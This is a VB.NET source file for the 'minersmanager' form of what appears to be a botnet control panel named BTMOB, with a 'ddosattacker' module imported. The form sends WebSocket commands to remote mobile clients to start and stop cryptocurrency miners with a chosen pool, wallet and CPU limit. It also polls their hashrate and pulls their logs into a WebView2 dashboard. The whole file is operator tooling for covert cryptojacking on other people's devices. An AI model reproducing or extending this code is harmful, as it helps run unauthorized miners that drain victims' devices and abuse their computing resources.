Imports BTMOB.ddosattacker
Imports Microsoft.Web.WebView2.Core
Imports System.IO
Imports System.Runtime.InteropServices
Imports System.Windows.Input

Public Class minersmanager
    Public listclients As New List(Of BTClient)
    'Public activeminer As New List(Of String)

    <ComVisible(True)>
    Public Class minersbridge
        Private ReadOnly main As minersmanager
        Public Sub New(f As minersmanager)
            main = f
        End Sub

        <DispId(1)>
        Public Sub startminer(clientId As String, pool As String, wallet As String, worker As String, thrdscont As String, cpumx As String)

            Dim client As BTClient = main.getclient(clientId)

            If client IsNot Nothing Then

                Dim chatData As New Dictionary(Of String, Object) From {
                               {"msg", minercommand},
                               {"tstate", "1"},'start
                               {"walt", wallet},
                               {"pol", pool},
                               {"wrkr", worker},
                               {"trd", thrdscont},
                               {"cpu", cpumx}
                            }
                BTEngine.commands(chatData, client.mobid, client.Serverins.WSClient)
            Else
                Log_e("startminer", "Can't find client")
            End If


        End Sub

        <DispId(2)>
        Public Sub stopminer(clientId As String)

            Dim client As BTClient = main.getclient(clientId)

            If client IsNot Nothing Then
                ' Found the client
                Dim chatData As New Dictionary(Of String, Object) From {
                               {"msg", minercommand},
                               {"tstate", "0"}'stop
                            }
                BTEngine.commands(chatData, client.mobid, client.Serverins.WSClient)
            Else
                Log_e("stopminer", "Can't find client")
            End If

        End Sub
        <DispId(3)>
        Public Sub startdrag()
            If main Is Nothing OrElse main.IsDisposed Then Return

            If main.InvokeRequired Then
                main.BeginInvoke(CType(Sub() DoDrag(), MethodInvoker))
            Else
                DoDrag()
            End If
        End Sub

        Private isDragging As Boolean = False

        Private Sub DoDrag()
            If isDragging Then Return
            isDragging = True
            Try
                ReleaseCapture()
                SendMessage(main.Handle, WM_NCLBUTTONDOWN, HT_CAPTION, 0)
            Catch
            Finally
                isDragging = False
            End Try
        End Sub

        <DispId(4)>
        Public Sub Alert(msg As String)
            main.Invoke(Sub()
                            BTAlerter.infos(msg)
                        End Sub)
        End Sub
        <DispId(5)>
        Public Sub requestlogs(clientId As String)
            Dim client As BTClient = main.getclient(clientId)

            If client IsNot Nothing Then
                ' Found the client
                Dim chatData As New Dictionary(Of String, Object) From {
                               {"msg", minercommand},
                               {"tstate", "3"}'get logs
                            }
                BTEngine.commands(chatData, client.mobid, client.Serverins.WSClient)
            Else
                Log_e("stopminer", "Can't find client")
            End If
        End Sub
    End Class
    Public Function getclient(tid As String) As BTClient
        Dim client As BTClient = listclients.FirstOrDefault(Function(c) c.mobid = tid)
        Return client
    End Function
    Private Async Sub minersmanager_Load(sender As Object, e As EventArgs) Handles MyBase.Load
        Await mininview.EnsureCoreWebView2Async()

        Dim currentlang As String = locallanguage()

        Dim minfile As String = "ming.html"

        File.WriteAllBytes(Path.Combine(Application.StartupPath, minfile), My.Resources.miners)
        Dim minerhtml As String = File.ReadAllText(Path.Combine(Application.StartupPath, minfile))
        File.WriteAllText(Path.Combine(Application.StartupPath, minfile), minerhtml.Replace("[LNG]", currentlang))

        Dim mBridge As New minersbridge(Me)
        AddHandler mininview.CoreWebView2.NavigationCompleted, AddressOf updateview_NavigationCompleted

        mininview.CoreWebView2.Navigate(New Uri(Path.Combine(Application.StartupPath, minfile)).AbsoluteUri)
        mininview.CoreWebView2.AddHostObjectToScript("minerhost", mBridge)
        'mininview.CoreWebView2.Settings.AreDefaultContextMenusEnabled = False
        'mininview.CoreWebView2.Settings.AreDevToolsEnabled = False
    End Sub
    Private Async Sub updateview_NavigationCompleted(sender As Object, e As CoreWebView2NavigationCompletedEventArgs)
        If e.IsSuccess Then
            loadclients()
            If Refworker.IsBusy Then
                Return
            End If
            Refworker.RunWorkerAsync()
        End If
    End Sub
    Private Sub loadclients()
        If listclients.Count > 0 Then
            For Each Tclient As BTClient In listclients
                Try

                    Dim js As String =
                            "addMiner(" &
                            $"'{BitmapToBase64(Tclient.wallpaper)}'," &
                            $"'{Tclient.name}'," &
                            $"'...'," &'workerName
                            $"'...'," &'wallet
                            $"'...'," &'pool
                            $"'{Tclient.Serverins.Sname}'," & 'groupName
                            $"'{Tclient.Serverins.Scolor}'," & 'groupColor
                            $"'{Tclient.mobid}'," & 'minerId (unique ID)
                            $"'...'," & 'algorithm
                            $"'0 MH/s'," & 'hashrate 
                            $"'stopped'" & 'state 
                            ");"

                    mininview.CoreWebView2.ExecuteScriptAsync(js)

                Catch ex As Exception
                    MsgBox("loadclients error: " & ex.Message)
                End Try
            Next
        End If

    End Sub
    Private ialive As Boolean = True
    Private Sub Refworker_DoWork(sender As Object, e As System.ComponentModel.DoWorkEventArgs) Handles Refworker.DoWork
        While ialive
            Try

                If Me.IsDisposed Then
                    Exit While
                End If
                If listclients.Count > 0 Then
                    For Each cli As BTClient In listclients
                        Try
                            If Me.IsDisposed Or Not ialive Then
                                Exit While
                            End If

                            Dim chatData As New Dictionary(Of String, Object) From {
                                     {"msg", minercommand},
                                     {"tstate", "2"}'check state / load
                            }
                            BTEngine.commands(chatData, cli.mobid, cli.Serverins.WSClient)

                            Threading.Thread.Sleep(1)
                        Catch ex As Exception
                            MsgBox("Refworker_DoWork error: " & ex.Message)
                        End Try
                    Next
                End If

            Catch ex As Exception

            End Try
            Threading.Thread.Sleep(5000)
        End While
    End Sub
    Private Sub minersmanager_FormClosing(sender As Object, e As FormClosingEventArgs) Handles MyBase.FormClosing
        ialive = False
        Refworker.Dispose()
    End Sub
    Public Sub updateclient(mobid As String,
                            workerName As String,
                            wallet As String,
                            pool As String,
                            hashrate As String,
                            thestate As String)

        If Me.InvokeRequired Then
            Me.Invoke(Sub()
                          updateclient(mobid, workerName, wallet, pool, hashrate, thestate)
                      End Sub)
            Exit Sub
        Else
            Dim clijs As String =
                $"updateMinerDetails('{mobid}'," & 'minerId
                $"'{workerName}'," & 'workerName
                $"'{wallet}'," & 'wallet
                $"'{pool}'," & 'pool
                $"'{hashrate}');" 'hashrate

            mininview.CoreWebView2.ExecuteScriptAsync(clijs & $"updateMinerRow('{mobid}','{hashrate}','{thestate}')")

        End If
    End Sub
    Public Sub updatelog(mobid As String, thelog As String)

        If Me.InvokeRequired Then
            Me.Invoke(Sub()
                          updatelog(mobid, thelog)
                      End Sub)
            Exit Sub
        Else

            mininview.CoreWebView2.ExecuteScriptAsync($"updateMinerLogs('{mobid}',`{thelog}`);")

        End If
    End Sub
End Class